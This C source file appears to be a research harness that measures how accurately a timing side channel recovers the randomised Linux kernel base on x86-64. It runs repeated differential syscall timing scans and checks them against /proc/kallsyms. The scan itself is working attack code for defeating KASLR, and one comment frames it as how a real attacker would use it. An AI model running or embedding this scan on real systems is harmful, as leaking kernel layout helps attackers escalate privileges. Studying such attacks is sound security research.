#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <limits.h>
#include <time.h>
#include <fcntl.h>
#include <sys/mman.h>
#include <sys/syscall.h>
#include <sys/wait.h>
#include <sched.h>
#include <unistd.h>
#include <x86intrin.h>

#define PAGE_SIZE       4096
#define PAGE_2MB        (1UL << 21)
#define ITERATIONS      100
#define WARMUP          10
#define VA_31_21_CANDIDATES (1U << 11)
#define PROBE_BASE_VA   0xF80000000UL
#define DIFF_THRESHOLD  7       /* target-specific delta after background removal */
#define OUTLIER         150     /* drop raw latencies >= this (base~95, signal~109) */

#define HARNESS_CORE    3       /* fixed probe core */
#define TARGET_NR       39      /* getpid on x86-64 */
#define NI_NR           999     /* non-interesting/control syscall */
#define KERNEL_IMAGE_BASE 0xffffffff80000000UL

#define MMAX            1       /* one fresh scan per trial; M is external */
#define CONSENSUS_FRAC  0.9     /* candidate needs >= this fraction of N trial hits */

typedef struct {
    int32_t diff;
} scan_result_t;

/*
 * harness.c -- accuracy harness for the differential KASLR scan (main_diff).
 *
 * One invocation performs one fresh scan per trial. Repeat this binary from an
 * external shell script when an M-run consensus is wanted.
 *
 * CONSENSUS MEMBERS ARE FRESH EXEC'd PROCESSES, not repeated scans in one
 * process. This matters: within a single process the user-space (stack/ASLR)
 * layout is fixed, so a candidate that happens to alias one of the process's
 * own pages fires as a CONSISTENT false positive across repeated in-process
 * scans and survives in-process consensus. A fresh exec re-randomizes that
 * layout, so such self-collision FPs are uncorrelated across runs and are
 * removed by cross-process consensus -- matching how a real attacker (who just
 * re-runs the tool) would operate.
 *
 * Architecture:
 *   worker mode : one process = one differential scan -> writes scan_result[2048]
 *                 into a shared mmap slot, exits. (fresh ASLR each time)
 *   parent mode : for each of N trials, fork+exec one worker and aggregate the
 *                 candidate hit counts. The final candidate and ground truth
 *                 are printed to stdout.
 *
 * No per-candidate latency log is emitted by this binary.
 *
 * parent: <offset_hex> [N_trials]
 * worker: w <core> <offset_hex> <target_nr> <ni_nr> <slot> <shm_path>
 */

static inline __attribute__((always_inline)) uint64_t timed_load(volatile void *ptr)
{
    uint64_t t0, t1;
    _mm_mfence(); _mm_lfence();
    t0 = __rdtsc();
    _mm_lfence();
    *(volatile uint64_t *)ptr;
    _mm_mfence(); _mm_lfence();
    t1 = __rdtsc();
    _mm_lfence();
    return t1 - t0;
}

static void pin_to_core(int core)
{
    if (core < 0 || core >= CPU_SETSIZE) return;
    cpu_set_t set; CPU_ZERO(&set); CPU_SET(core, &set);
    if (sched_setaffinity(0, sizeof(set), &set) != 0) perror("sched_setaffinity");
}

/* Read a live kernel symbol from kallsyms for the accuracy oracle. */
static int read_kallsyms_symbol(const char *wanted, uintptr_t *addr_out)
{
    FILE *f = fopen("/proc/kallsyms", "r");
    if (!f) return -1;

    uintptr_t found = 0;
    char line[512];
    while (fgets(line, sizeof(line), f)) {
        unsigned long addr;
        char type;
        char name[128];
        if (sscanf(line, "%lx %c %127s", &addr, &type, name) != 3)
            continue;
        if (strcmp(name, wanted) == 0 && addr != 0) {
            found = (uintptr_t)addr;
            break;
        }
    }
    fclose(f);

    if (!found) return -1;
    *addr_out = found;
    return 0;
}

static double now_ms(void)
{
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return ts.tv_sec * 1000.0 + ts.tv_nsec / 1e6;
}

/* ---------------- worker: one differential scan into shm slot ---------------- */
static int run_worker(int argc, char *argv[])
{
    if (argc < 8) { fprintf(stderr, "bad worker args\n"); return 2; }
    int core          = atoi(argv[2]);
    uintptr_t low     = strtoull(argv[3], NULL, 16) & 0x1FFFFF;
    long target_nr    = atol(argv[4]);
    long ni_nr        = atol(argv[5]);
    int slot          = atoi(argv[6]);
    const char *shm   = argv[7];

    pin_to_core(core);

    uintptr_t base_va = PROBE_BASE_VA;
    size_t region_size = (size_t)VA_31_21_CANDIDATES * (1UL << 21) + PAGE_SIZE;
    void *region = mmap((void *)base_va, region_size, PROT_READ | PROT_WRITE,
                        MAP_PRIVATE | MAP_ANONYMOUS | MAP_FIXED | MAP_NORESERVE, -1, 0);
    if (region == MAP_FAILED) { perror("worker mmap"); return 2; }
    for (unsigned int c = 0; c < VA_31_21_CANDIDATES; c++) {
        uintptr_t pv = base_va + ((size_t)c << 21) + low;
        *(volatile uint8_t *)(pv & ~0xFFFUL) = 0;
        *(volatile uint8_t *)pv = 0;
    }

    int fd = open(shm, O_RDWR);
    if (fd < 0) { perror("worker open shm"); return 2; }
    size_t shm_sz = (size_t)MMAX * VA_31_21_CANDIDATES * sizeof(scan_result_t);
    scan_result_t *out = mmap(NULL, shm_sz, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
    if (out == MAP_FAILED) { perror("worker mmap shm"); return 2; }
    scan_result_t *results = out + (size_t)slot * VA_31_21_CANDIDATES;

    for (unsigned int candidate = 0; candidate < VA_31_21_CANDIDATES; candidate++) {
        uintptr_t probe_va = base_va + ((size_t)candidate << 21) + low;
        volatile void *A = (volatile void *)probe_va;

        uint64_t tb_t = 0, tp_t = 0, tb_n = 0, tp_n = 0;
        int cb_t = 0, cp_t = 0, cb_n = 0, cp_n = 0;

        for (int iter = 0; iter < ITERATIONS; iter++) {
            *(volatile uint64_t *)A; _mm_mfence(); _mm_lfence();
            uint64_t base_t = timed_load(A);
            syscall(target_nr);
            uint64_t probe_t = timed_load(A);

            *(volatile uint64_t *)A; _mm_mfence(); _mm_lfence();
            uint64_t base_n = timed_load(A);
            syscall(ni_nr);
            uint64_t probe_n = timed_load(A);

            if (iter >= WARMUP) {
                if (base_t  < OUTLIER) { tb_t += base_t;  cb_t++; }
                if (probe_t < OUTLIER) { tp_t += probe_t; cp_t++; }
                if (base_n  < OUTLIER) { tb_n += base_n;  cb_n++; }
                if (probe_n < OUTLIER) { tp_n += probe_n; cp_n++; }
            }
        }
        int64_t avg_base_t = cb_t ? (int64_t)(tb_t / cb_t) : 0;
        int64_t avg_probe_t = cp_t ? (int64_t)(tp_t / cp_t) : 0;
        int64_t avg_base_n = cb_n ? (int64_t)(tb_n / cb_n) : 0;
        int64_t avg_probe_n = cp_n ? (int64_t)(tp_n / cp_n) : 0;
        int64_t dt = avg_probe_t - avg_base_t;
        int64_t dn = avg_probe_n - avg_base_n;
        results[candidate].diff = (int32_t)(dt - dn);
    }
    munmap(out, shm_sz);
    munmap(region, region_size);
    return 0;
}

/* ---------------- parent: one scan per trial; M is external --------------- */
int main(int argc, char *argv[])
{
    if (argc > 1 && strcmp(argv[1], "w") == 0)
        return run_worker(argc, argv);

    if (argc < 2) {
        fprintf(stderr, "Usage: %s <offset_hex> [N_trials]\n", argv[0]);
        return 1;
    }

    const int core = HARNESS_CORE;
    const char *offset_hex = argv[1];
    const uintptr_t fixed_low = strtoull(offset_hex, NULL, 16) & 0x1FFFFF;
    const int N = (argc >= 3) ? atoi(argv[2]) : 100;
    if (N <= 0) {
        fprintf(stderr, "N_trials must be positive\n");
        return 1;
    }

    uintptr_t jiffies_addr;
    if (read_kallsyms_symbol("jiffies", &jiffies_addr) != 0) {
        fprintf(stderr,
                "cannot read a nonzero jiffies address from /proc/kallsyms; "
                "run with permission to read kernel symbols\n");
        return 1;
    }
    uintptr_t jiffies_base = jiffies_addr & ~(uintptr_t)(PAGE_2MB - 1);
    if (jiffies_base < KERNEL_IMAGE_BASE ||
        ((jiffies_base - KERNEL_IMAGE_BASE) % PAGE_2MB) != 0) {
        fprintf(stderr, "unexpected jiffies address: 0x%016lx\n",
                (unsigned long)jiffies_addr);
        return 1;
    }
    uintptr_t jiffies_low = jiffies_addr & (PAGE_2MB - 1);
    if (fixed_low != jiffies_low) {
        fprintf(stderr,
                "offset mismatch: supplied 0x%lx, jiffies low offset is 0x%lx\n",
                (unsigned long)fixed_low, (unsigned long)jiffies_low);
        return 1;
    }
    unsigned long slide = (unsigned long)((jiffies_base - KERNEL_IMAGE_BASE) / PAGE_2MB);
    if (slide >= VA_31_21_CANDIDATES) {
        fprintf(stderr, "kernel slide is outside candidate range: %lu\n", slide);
        return 1;
    }
    char target_s[16], ni_s[16], core_s[16], slot_s[16];
    snprintf(target_s, sizeof(target_s), "%d", TARGET_NR);
    snprintf(ni_s, sizeof(ni_s), "%d", NI_NR);
    snprintf(core_s, sizeof(core_s), "%d", core);
    snprintf(slot_s, sizeof(slot_s), "%d", 0);

    char self[4096];
    ssize_t sl = readlink("/proc/self/exe", self, sizeof(self) - 1);
    if (sl < 0) { perror("readlink"); return 1; }
    self[sl] = '\0';

    char shmpath[] = "/tmp/harness_shmXXXXXX";
    int fd = mkstemp(shmpath);
    if (fd < 0) { perror("mkstemp"); return 1; }
    size_t shm_sz = (size_t)MMAX * VA_31_21_CANDIDATES * sizeof(scan_result_t);
    if (ftruncate(fd, shm_sz) != 0) { perror("ftruncate"); return 1; }
    scan_result_t (*results)[VA_31_21_CANDIDATES] =
        mmap(NULL, shm_sz, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
    if (results == MAP_FAILED) { perror("mmap shm"); return 1; }

    int *hits = calloc(VA_31_21_CANDIDATES, sizeof(*hits));
    if (!hits) {
        fprintf(stderr, "allocation failed\n");
        return 1;
    }

    double t0 = now_ms();
    for (int trial = 0; trial < N; trial++) {
        pid_t pid = fork();
        if (pid < 0) {
            perror("fork");
            return 1;
        }
        if (pid == 0) {
            execl(self, self, "w", core_s, offset_hex, target_s, ni_s,
                  slot_s, shmpath, (char *)NULL);
            _exit(127);
        }
        int status;
        if (waitpid(pid, &status, 0) < 0 ||
            !WIFEXITED(status) || WEXITSTATUS(status) != 0) {
            fprintf(stderr, "worker failed on trial %d\n", trial + 1);
            return 1;
        }
        for (unsigned int c = 0; c < VA_31_21_CANDIDATES; c++) {
            int32_t diff = results[0][c].diff;
            if (diff > DIFF_THRESHOLD)
                hits[c]++;
        }
    }
    double elapsed_ms = now_ms() - t0;

    printf("elapsed_ms=%.2f\n", elapsed_ms);
    int consensus_min = (int)(CONSENSUS_FRAC * N);

    printf("candidate_list=[");
    int first = 1;
    for (unsigned int c = 0; c < VA_31_21_CANDIDATES; c++) {
        if (hits[c] < consensus_min)
            continue;
        uintptr_t candidate_addr = KERNEL_IMAGE_BASE +
                                   ((uintptr_t)c * PAGE_2MB) + fixed_low;
        if (!first)
            putchar(',');
        printf("0x%016lx", (unsigned long)candidate_addr);
        first = 0;
    }
    printf("]\n");
    printf("ground_truth=0x%016lx\n", (unsigned long)jiffies_addr);

    munmap(results, shm_sz);
    close(fd);
    unlink(shmpath);
    free(hits);
    return 0;
}
